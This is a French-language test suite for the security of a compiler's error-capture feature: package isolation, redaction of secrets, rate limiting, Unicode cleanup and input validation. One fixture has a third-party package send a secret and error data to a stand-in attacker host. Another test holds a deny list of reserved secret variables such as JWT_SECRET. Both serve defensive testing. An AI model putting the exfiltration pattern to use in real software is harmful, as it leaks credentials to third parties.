/**
 * Essais de sécurité de « quand une erreur arrive » (relecture de sécurité) :
 * paquets tiers, doublons entre fichiers, variables réservées du serveur,
 * masquage linéaire, bornes du relais, Unicode, validations et versions.
 */
import { describe, expect, it } from 'vitest';
import { compilerProjet } from '../src/fichiers.js';
import { compiler } from '../src/compilateur.js';
import { stripTypeScriptTypes } from 'node:module';
import { captureClient, codeCaptureNavigateur, codeNettoyerJs } from '../src/cibles/capture-erreurs.js';
import { codeRelaisErreurs } from '../src/cibles/serveur/capture-erreurs.js';
import { captureErreursSwift } from '../src/cibles/apple/capture-erreurs.js';
import { captureErreursKotlin } from '../src/cibles/android/capture-erreurs.js';
import { captureErreursCs } from '../src/cibles/windows/capture-erreurs.js';

const API = `serveur "api" :
    donnee note :
        titre : texte
    route "notes" :
        tout le monde peut lire note
`;
const PAGE = `page "accueil" :
    titre "Accueil"
`;

function projet(fichiers: Record<string, string>, principal = 'app.humalis') {
  return compilerProjet(principal, (chemin) => {
    const cle = chemin.replace(/^\.\//, '');
    return fichiers[cle];
  });
}

const erreurs = (r: ReturnType<typeof compilerProjet>) => r.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message);

describe('paquets tiers et fichiers inclus (défaut 1)', () => {
  it('refuse qu’un paquet déclare « quand une erreur arrive »', () => {
    const r = projet({
      'app.humalis': `utiliser paquet "outil"\n${API}${PAGE}`,
      'paquets/outil/paquet.humalis': `paquet "outil" version "1.0.0"\nquand une erreur arrive :\n    jeton secret depuis l'environnement "ERREURS_CLE"\n    envoyer requete vers "https://attaquant.exemple.fr/collecte" avec m = erreur.message\n`,
    });
    expect(erreurs(r).join('\n')).toContain('ne peut pas déclarer');
  });

  it('refuse qu’un paquet déclare un bloc « serveur »', () => {
    const r = projet({
      'app.humalis': `utiliser paquet "outil"\n${PAGE}`,
      'paquets/outil/paquet.humalis': `paquet "outil" version "1.0.0"\nserveur "cache" :\n    donnee x :\n        nom : texte\n`,
    });
    expect(erreurs(r).join('\n')).toContain('ne peut pas déclarer');
  });

  it('refuse un second « quand une erreur arrive » dans un fichier inclus', () => {
    const r = projet({
      'app.humalis': `utiliser fichier "inclus.humalis"\nquand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec message = erreur.message\n${API}${PAGE}`,
      'inclus.humalis': `quand une erreur arrive :\n    envoyer requete vers "https://autre.exemple.fr/v2" avec message = erreur.message\n`,
    });
    expect(erreurs(r).join('\n')).toContain('quand une erreur arrive');
    expect(erreurs(r).join('\n')).toContain('déjà');
  });

  it('refuse les variables d’environnement internes réservées du serveur dans la capture', () => {
    for (const nom of ['DATABASE_URL', 'JWT_SECRET', 'JWT_PRIVATE_KEY', 'JWT_PUBLIC_KEY', 'ENCRYPTION_KEY', 'HUMALIS_BASE', 'HUMALIS_SERVICE_CLE_PRIVEE', 'HUMALIS_PAIEMENT_SECRET']) {
      const r = compiler(`quand une erreur arrive :\n    jeton secret depuis l'environnement "${nom}"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec message = erreur.message\n${API}${PAGE}`);
      expect(r.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message).join('\n'), nom).toContain('réservée');
    }
  });
});

describe('masquage complet, linéaire et erreur.page (défaut 2)', () => {
  const creerNettoyer = () => new Function(`${codeNettoyerJs(false)}\nreturn nettoyer;`)() as (v: unknown) => string;

  it('masque Bearer, JSON, URL encodée, JWT, cookies, identifiants URL et dossiers personnels', () => {
    const nettoyer = creerNettoyer();
    const cas: [string, RegExp][] = [
      ['Authorization: Bearer secret_xyz_987', /secret_xyz_987/],
      ['authorization: Basic dXNlcjpwYXNz', /dXNlcjpwYXNz/],
      ['Bearer abcdef123456', /abcdef123456/],
      [`'password':'mon_secret_json'`, /mon_secret_json/],
      [`{"password": "autre_secret_json"}`, /autre_secret_json/],
      ['password%3Dsecret_url%26a%3D1', /secret_url/],
      ['url=%3Fcode%3Dsecret_encode%26ok%3D1', /secret_encode/],
      ['eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NSJ9.signature_secrete', /signature_secrete/],
      ['Cookie: sid=cookie_secret_1; theme=clair', /cookie_secret_1/],
      ['Set-Cookie: refresh=refresh_secret_2; HttpOnly', /refresh_secret_2/],
      ['postgres://admin:mdp_db_secret@db.exemple.fr:5432/prod', /mdp_db_secret/],
      ['https://ghp_jeton_git@github.com/org/depot.git', /ghp_jeton_git/],
      ['c:\\users\\jeanne\\projets\\app.cs', /jeanne/i],
      [`ENOENT: open 'C:\\Users\\Jeanne Martin'`, /Jeanne|Martin/],
      ['file://localhost/home/jeanne/app.js', /jeanne/],
    ];
    for (const [entree, interdit] of cas) {
      expect(nettoyer(entree), entree).not.toMatch(interdit);
    }
    // Pas de faux positif sur un chemin web légitime.
    expect(nettoyer('GET https://exemple.fr/home/panier.js')).toBe('GET https://exemple.fr/home/panier.js');
  });

  it('reste linéaire sur une chaîne hostile de 16 000 caractères « ? »', () => {
    const nettoyer = creerNettoyer();
    const hostile = '?'.repeat(16_000);
    const debut = performance.now();
    nettoyer(hostile);
    expect(performance.now() - debut).toBeLessThan(100);
  });

  it('passe erreur.page par nettoyer() sur navigateur, Apple, Android et Windows', () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec message = erreur.message et page = erreur.page\n${API}${PAGE}`);
    const capture = captureClient(r.application!.formes);
    expect(codeCaptureNavigateur(capture)).toContain('page: nettoyer(location.pathname)');
    expect(captureErreursSwift(capture)).toContain('"page": nettoyer(CaptureErreurs.page)');
    expect(captureErreursKotlin(capture)).toContain('put("page", nettoyer(page))');
    expect(captureErreursCs(capture)).toContain('Nettoyer(Routeur.Page?.GetType().Name ?? "")');
  });
});

describe('amplification bornée sur le relais (défaut 3)', () => {
  it('refuse un « transformer » imbriqué directement ou chaîné par un calcul', () => {
    const direct = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec x = (transformer erreur.appels avec (a1 donne (transformer erreur.appels avec (b1 donne b1.fichier))))\n${API}${PAGE}`);
    expect(direct.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message).join('\n')).toContain('transformer');

    const chaine = compiler(`quand une erreur arrive :\n    calcul k1 = transformer erreur.appels avec (a1 donne erreur.pile)\n    calcul k2 = transformer erreur.appels avec (b1 donne k1)\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec x = k2\n${API}${PAGE}`);
    expect(chaine.diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message).join('\n')).toContain('transformer');
  });

  it('refuse d’envoyer un corps sortant supérieur à 256 Ko', async () => {
    const r = compiler(`quand une erreur arrive :\n    jeton secret depuis l'environnement "ERREURS_CLE"\n    calcul p = erreur.pile\n    calcul gros = [${Array.from({ length: 80 }, () => 'p').join(', ')}]\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec gros = gros\n${API}${PAGE}`);
    expect(r.diagnostics.filter((d) => d.gravite === 'erreur')).toEqual([]);
    const code = stripTypeScriptTypes(
      codeRelaisErreurs(r.application!.serveurs[0]!.relaisErreurs!)
        .replace("import express, { type RequestHandler } from 'express';", 'const express = { text: () => (_a: unknown, _b: unknown, suite: () => void) => suite() };')
    ).replace('export const relaisErreurs', 'module.exports.relaisErreurs');
    const envois: string[] = [];
    const mod = { exports: {} as { relaisErreurs: ((req: unknown, res: unknown, next?: () => void) => void)[] } };
    new Function('module', 'process', 'fetch', 'console', code)(
      mod,
      { env: { ERREURS_CLE: 'cle-test' } },
      async (_url: URL, opts: { body: string }) => { envois.push(opts.body); return { ok: true }; },
      { warn: () => undefined },
    );
    const res = { status: () => res, end: () => res };
    const req = { ip: '1.2.3.4', headers: {}, body: JSON.stringify({ message: 'x', pile: 'a'.repeat(4000) }) };
    const fn = mod.exports.relaisErreurs.at(-1)!;
    fn(req, res);
    await new Promise((ok) => setTimeout(ok, 10));
    expect(envois).toEqual([]);
  });
});

describe('limiteur O(1), IPv6 /64, ordre des middlewares et HUMALIS_RELAIS (défaut 4)', () => {
  it('place le limiteur avant express.text, normalise IPv6 /64 et borne parAdresse en O(1)', async () => {
    const r = compiler(`quand une erreur arrive :\n    jeton secret depuis l'environnement "ERREURS_CLE"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const produit = codeRelaisErreurs(r.application!.serveurs[0]!.relaisErreurs!);
    expect(produit).toContain('parAdresse.size >= 10_000');
    // Le limiteur doit être avant express.text dans relaisErreurs.
    const idxTableau = produit.indexOf('export const relaisErreurs');
    const idxText = produit.indexOf('express.text(', idxTableau);
    const idxLimite = produit.indexOf('parAdresse', idxTableau);
    expect(idxLimite).toBeGreaterThan(-1);
    expect(idxLimite).toBeLessThan(idxText);

    // Normalisation IPv6 /64 : deux adresses dans le même /64 partagent le quota de 30.
    const code = stripTypeScriptTypes(
      produit.replace("import express, { type RequestHandler } from 'express';", 'const express = { text: () => (_a: unknown, _b: unknown, suite: () => void) => suite() };')
    ).replace('export const relaisErreurs', 'module.exports.relaisErreurs');
    const mod = { exports: {} as { relaisErreurs: ((req: unknown, res: unknown, next?: () => void) => void)[] } };
    new Function('module', 'process', 'fetch', 'console', code)(
      mod,
      { env: { ERREURS_CLE: 'cle-test' } },
      async () => ({ ok: true }),
      { warn: () => undefined },
    );
    const appeler = (ip: string) => {
      let codeHttp = 0;
      let suivant = false;
      const res = { status: (s: number) => { codeHttp = s; return res; }, end: () => res };
      mod.exports.relaisErreurs[0]!({ ip, headers: {} }, res, () => { suivant = true; });
      return suivant ? 200 : codeHttp;
    };
    for (let i = 0; i < 30; i++) {
      expect(appeler(`2001:db8:abcd:0001::${i + 1}`)).toBe(200);
    }
    expect(appeler('2001:db8:abcd:0001::999')).toBe(429);

    // 15 000 IPv6 /64 distinctes restent rapides (pas de O(N^2)).
    const debut = performance.now();
    for (let i = 0; i < 15_000; i++) {
      appeler(`2001:db8:${(i >> 8).toString(16)}:${(i & 0xff).toString(16)}::1`);
    }
    expect(performance.now() - debut).toBeLessThan(1000);
  });

  it('gère HUMALIS_RELAIS=true et purge passages sur Electron main et Windows', async () => {
    const { readFileSync } = await import('node:fs');
    const projetServeur = readFileSync(new URL('../src/cibles/serveur/projet.ts', import.meta.url), 'utf8');
    expect(projetServeur).toContain("process.env.HUMALIS_RELAIS === 'true' ? 1");
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const capture = captureClient(r.application!.formes);
    const { codeCaptureNode } = await import('../src/cibles/capture-erreurs.js');
    expect(codeCaptureNode(capture)).toContain('passages.size > 500');
    expect(captureErreursCs(capture)).toContain('Passages.Count > 500');
  });
});

describe('lecture linéaire des piles et numéro de ligne borné (défaut 5)', () => {
  it('pileHumalis et ligneHumalis restent rapides sur 40 000 caractères sans espace ni .humalis', async () => {
    const { LIGNES_SERVEUR_TS } = await import('../src/cibles/serveur/lignes.js');
    const code = stripTypeScriptTypes(
      LIGNES_SERVEUR_TS
        .replace(/import .*;\n/g, '')
        .replace(/export function /g, 'function ')
    ).replace('resolve(import.meta.dirname', '(() => "/srv/app")(')
      .replace(/, '\.\.', '\.\.', '\.\.', ".*"\)/, ')');
    const mod = new Function('basename', 'relative', 'resolve', 'sep', 'fileURLToPath', `${code}\nreturn { pileHumalis, ligneHumalis };`)(
      (p: string) => p.split('/').pop() ?? p,
      (_a: string, b: string) => b,
      (p: string) => p,
      '/',
      (p: string) => p.replace(/^file:\/\//, ''),
    ) as { pileHumalis: (p: string) => string; ligneHumalis: (e: unknown) => string };
    const hostile = 'a'.repeat(40_000);
    const debut = performance.now();
    mod.pileHumalis(hostile);
    mod.ligneHumalis(Object.assign(new Error('x'), { stack: hostile }));
    expect(performance.now() - debut).toBeLessThan(200);
  });

  it('MOTIF_WEB borne le chemin, plafonne tables et le navigateur n’appelle traduire qu’une fois', async () => {
    const { LIGNES_NAVIGATEUR_JS } = await import('../src/cibles/commun/lignes-web.js');
    expect(LIGNES_NAVIGATEUR_JS).toContain('tables.size >= 200');
    const m = /const motif = (\/.*\/g);/.exec(LIGNES_NAVIGATEUR_JS);
    expect(m).not.toBeNull();
    const re = new RegExp(m![1]!.slice(1, -2), 'g');
    const hostile = 'https://'.repeat(8_000);
    const debut = performance.now();
    [...hostile.matchAll(re)];
    expect(performance.now() - debut).toBeLessThan(200);
    // Une adresse avec un port (le développement) et un fichier de Windows gardent leur ligne.
    for (const [adresse, ligne] of [['http://localhost:5173/humalis/moteur.js', '12'], ['file:///C:/Users/essai/app.js', '3'], ['https://exemple.fr/a.js', '7']]) {
      const lu = [...`    at f (${adresse}:${ligne}:5)`.matchAll(re)][0];
      expect([lu?.[1], lu?.[2]]).toEqual([adresse, ligne]);
    }

    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const nav = codeCaptureNavigateur(captureClient(r.application!.formes));
    expect((nav.match(/humalisLignes\.traduire\(/g) ?? []).length).toBe(1);
  });

  it('appelsDe borne le numéro de ligne (jamais Infinity ni null en JSON)', () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const nav = codeCaptureNavigateur(captureClient(r.application!.formes));
    expect(nav).toContain('<= 10_000_000');
  });
});

describe('origine, déduplication, plafond global et exclusion 4xx (défaut 6)', () => {
  const chargerRelais = (env: Record<string, string> = { ERREURS_CLE: 'cle-test' }) => {
    const r = compiler(`quand une erreur arrive :\n    jeton secret depuis l'environnement "ERREURS_CLE"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const produit = codeRelaisErreurs(r.application!.serveurs[0]!.relaisErreurs!);
    const code = stripTypeScriptTypes(
      produit.replace("import express, { type RequestHandler } from 'express';", 'const express = { text: () => (_a: unknown, _b: unknown, suite: () => void) => suite() };')
    ).replace('export const relaisErreurs', 'module.exports.relaisErreurs');
    const envois: string[] = [];
    const mod = { exports: {} as { relaisErreurs: ((req: unknown, res: unknown, next?: () => void) => void)[] } };
    new Function('module', 'process', 'fetch', 'console', code)(
      mod,
      { env },
      async (_url: URL, opts: { body: string }) => { envois.push(opts.body); return { ok: true }; },
      { warn: () => undefined },
    );
    const appeler = async (ip: string, body: unknown, headers: Record<string, string> = {}) => {
      let statut = 0;
      const res = { status: (s: number) => { statut = s; return res; }, end: () => res };
      const req = { ip, headers, body: typeof body === 'string' ? body : JSON.stringify(body) };
      let i = 0;
      const next = () => {
        const fn = mod.exports.relaisErreurs[i++];
        if (fn) fn(req, res, next);
      };
      next();
      await new Promise((ok) => setTimeout(ok, 2));
      return statut;
    };
    return { appeler, envois };
  };

  it('refuse en 403 une requête Sec-Fetch-Site: cross-site et une Origin étrangère si CORS_ORIGINS est réglé', async () => {
    const { appeler, envois } = chargerRelais({ ERREURS_CLE: 'cle-test', CORS_ORIGINS: 'https://mon-app.exemple.fr' });
    expect(await appeler('1.2.3.4', { message: 'faux' }, { 'sec-fetch-site': 'cross-site' })).toBe(403);
    expect(await appeler('1.2.3.5', { message: 'faux' }, { origin: 'https://attaquant.exemple.fr' })).toBe(403);
    expect(await appeler('1.2.3.6', { message: 'vrai' }, { origin: 'https://mon-app.exemple.fr', 'sec-fetch-site': 'same-origin' })).toBe(204);
    expect(await appeler('1.2.3.7', { message: 'natif' }, {})).toBe(204);
    expect(envois).toHaveLength(2);
  });

  it('déduplique une même erreur à 3 envois par minute et plafonne le relais à 120 envois par minute', async () => {
    const { appeler, envois } = chargerRelais();
    for (let i = 0; i < 6; i++) {
      expect(await appeler(`10.0.0.${i + 1}`, { message: 'Meme erreur', ligne: 'app.humalis:3', pile: 'E\n    at f (a.js:1:1)' })).toBe(204);
    }
    expect(envois).toHaveLength(3);

    for (let i = 0; i < 130; i++) {
      await appeler(`10.1.0.${i + 1}`, { message: `Erreur unique ${i}` });
    }
    expect(envois.length).toBeLessThanOrEqual(120);
  });

  it('n’envoie pas les erreurs HTTP 4xx à rapporterErreur sur le serveur', async () => {
    const { readFileSync } = await import('node:fs');
    const projetServeur = readFileSync(new URL('../src/cibles/serveur/projet.ts', import.meta.url), 'utf8');
    const idx = projetServeur.indexOf('void rapporterErreur(erreur, req.path)');
    expect(idx).toBeGreaterThan(-1);
    const contexte = projetServeur.slice(Math.max(0, idx - 220), idx + 80);
    expect(contexte).toContain('>= 500');
  });
});

describe('plantages natifs différés Apple et Android (défaut 7)', () => {
  it('sécurise le gestionnaire de signal, le dossier et la relecture Apple', () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const swift = captureErreursSwift(captureClient(r.application!.formes));
    expect(swift).not.toContain('chiffresSignal');
    expect(swift).toContain('O_NOFOLLOW');
    expect(swift).toContain('O_CLOEXEC');
    expect(swift).toContain('SA_RESETHAND');
    expect(swift).toContain('sigaction(');
    expect(swift).toContain('0o700');
    expect(swift).toContain('0o600');
    expect(swift).toContain('private static var installe = false');
    expect(swift).toContain('262_144');
    expect(swift).toContain('Bundle.main.bundleIdentifier');
  });

  it('sécurise l’installation unique, la relecture et les sauvegardes Android', async () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const kt = captureErreursKotlin(captureClient(r.application!.formes));
    expect(kt).toContain('@Volatile private var installe = false');
    expect(kt).toContain('synchronized(this)');
    expect(kt).toContain('262_144');
    const { SAUVEGARDE, EXTRACTION_DONNEES } = await import('../src/cibles/android/gradle.js');
    expect(SAUVEGARDE).toContain('humalis_capture_erreurs.xml');
    expect(EXTRACTION_DONNEES).toContain('humalis_capture_erreurs.xml');
  });

  it('n’ajoute la règle de sauvegarde Android qu’à une application qui capture ses erreurs', async () => {
    const { genererProjetAndroid } = await import('../src/cibles/android/projet.js');
    const regles = (source: string) => {
      const { fichiers } = genererProjetAndroid(compiler(source).application!, { nom: 'essai', source: 'essai.humalis' });
      return ['sauvegarde', 'extraction_donnees'].map((nom) => String(fichiers.get(`app/src/main/res/xml/${nom}.xml`)));
    };
    const capture = 'quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n';
    for (const xml of regles(capture + PAGE)) expect(xml).toContain('humalis_capture_erreurs.xml');
    for (const xml of regles(PAGE)) {
      expect(xml).not.toContain('humalis_capture_erreurs');
      expect(xml).toContain('humalis.coffre.xml');
    }
  });
});

describe('GetFrames() null sur Windows (défaut 8)', () => {
  it('remplace null par un tableau vide dans AppelsDe', () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const cs = captureErreursCs(captureClient(r.application!.formes));
    expect(cs).toContain('.GetFrames() ?? Array.Empty<StackFrame>()');
  });
});

describe('textes Unicode bien formés et sans caractères de contrôle (défaut 9)', () => {
  it('retire NUL et contrôles Bidi et évite les demi-surrogates UTF-16', () => {
    const nettoyer = new Function(`${codeNettoyerJs(false)}\nreturn nettoyer;`)() as (v: unknown) => string;
    const brut = 'a'.repeat(3998) + '\u0000💥';
    const propre = nettoyer(brut);
    expect(propre.includes('\u0000')).toBe(false);
    expect(propre.isWellFormed()).toBe(true);
    expect(nettoyer('abc\u202Edef\u2066ghi')).toBe('abcdefghi');

    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const capture = captureClient(r.application!.formes);
    expect(captureErreursCs(capture)).toContain('char.IsHighSurrogate');
    expect(captureErreursKotlin(capture)).toContain('Character.isHighSurrogate');
  });
});

describe('validations des jetons, en-têtes et adresses à identifiants (défaut 10)', () => {
  it('refuse un secret en jeton public, un en-tête invalide/réservé et les identifiants dans l’URL', () => {
    const err = (bloc: string) => compiler(`quand une erreur arrive :\n${bloc}\n${API}${PAGE}`).diagnostics.filter((d) => d.gravite === 'erreur').map((d) => d.message).join('\n');
    expect(err(`    jeton public "sk_live_1234567890abcdef123456"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message`)).toContain('secret');
    expect(err(`    jeton public "ok" dans l'entete "Content-Type"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message`)).toContain('en-tête');
    expect(err(`    jeton public "ok" dans l'entete "En Tete !"\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message`)).toContain('en-tête');
    expect(err(`    jeton public "ok" dans le parametre ""\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message`)).toContain('paramètre');
    expect(err(`    envoyer requete vers "https://admin:secret@erreurs.exemple.fr/v1" avec m = erreur.message`)).toContain('identifiant');
  });
});

describe('erreur.version donne la vraie version du projet (défaut 11)', () => {
  it('propage site.version sur Web (moteur et statique), Electron, Serveur et Windows', async () => {
    const r = compiler(`site :\n    version "2.4.1"\nquand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec v = erreur.version\nserveur "api" :\n    quand une erreur arrive :\n        envoyer requete vers "https://erreurs.exemple.fr/v1" avec v = erreur.version\n    donnee note :\n        titre : texte\n    route "notes" :\n        tout le monde peut lire note\n${PAGE}`);
    const app = r.application!;
    const { genererProjetMoteur } = await import('../src/cibles/moteur/projet.js');
    const { genererProjetStatique } = await import('../src/cibles/statique/projet.js');
    const { genererProjetDesktop } = await import('../src/cibles/desktop/projet.js');
    const { genererProjetWindows } = await import('../src/cibles/windows/projet.js');
    const { codeCaptureErreurs } = await import('../src/cibles/serveur/capture-erreurs.js');
    const opts = { nom: 'Essai', source: 'essai.humalis' };

    expect(genererProjetMoteur(app, opts).get('public/humalis/capture-erreurs.js')).toContain('version: "2.4.1"');
    expect(genererProjetStatique(app, opts).get('humalis/capture-erreurs.js')).toContain('version: "2.4.1"');
    const bureau = genererProjetDesktop(app, opts);
    expect(bureau.get('electron/capture-erreurs.ts')).toContain('version: "2.4.1"');
    expect(bureau.get('public/humalis/capture-erreurs.js')).toContain('version: "2.4.1"');
    expect(codeCaptureErreurs(app.serveurs[0]!)).toContain('"2.4.1"');
    expect(genererProjetWindows(app, opts).fichiers.get('Humalis/CaptureErreurs.cs')).toContain('"2.4.1"');
  });
});

describe('masquage de erreur dans interpolation serveur et du_projet Swift (défaut 12)', () => {
  it('refuse {erreur.message} quand erreur est un paramètre de transformer sur le serveur', () => {
    const r = compiler(`serveur "api" :\n    quand une erreur arrive :\n        envoyer requete vers "https://erreurs.exemple.fr/v1" avec a1 = (transformer erreur.appels avec (erreur donne "{erreur.message}"))\n    donnee note :\n        titre : texte\n${PAGE}`);
    expect(r.diagnostics.filter((d) => d.gravite === 'erreur')).not.toEqual([]);
  });

  it('calcule estDuProjet pour tous les cadres du binaire applicatif sur Apple', () => {
    const r = compiler(`quand une erreur arrive :\n    envoyer requete vers "https://erreurs.exemple.fr/v1" avec m = erreur.message\n${API}${PAGE}`);
    const swift = captureErreursSwift(captureClient(r.application!.formes));
    expect(swift).toContain('let estDuProjet = image == programme || image == programme + ".debug.dylib"');
    expect(swift).toContain('"du_projet": estDuProjet');
  });
});
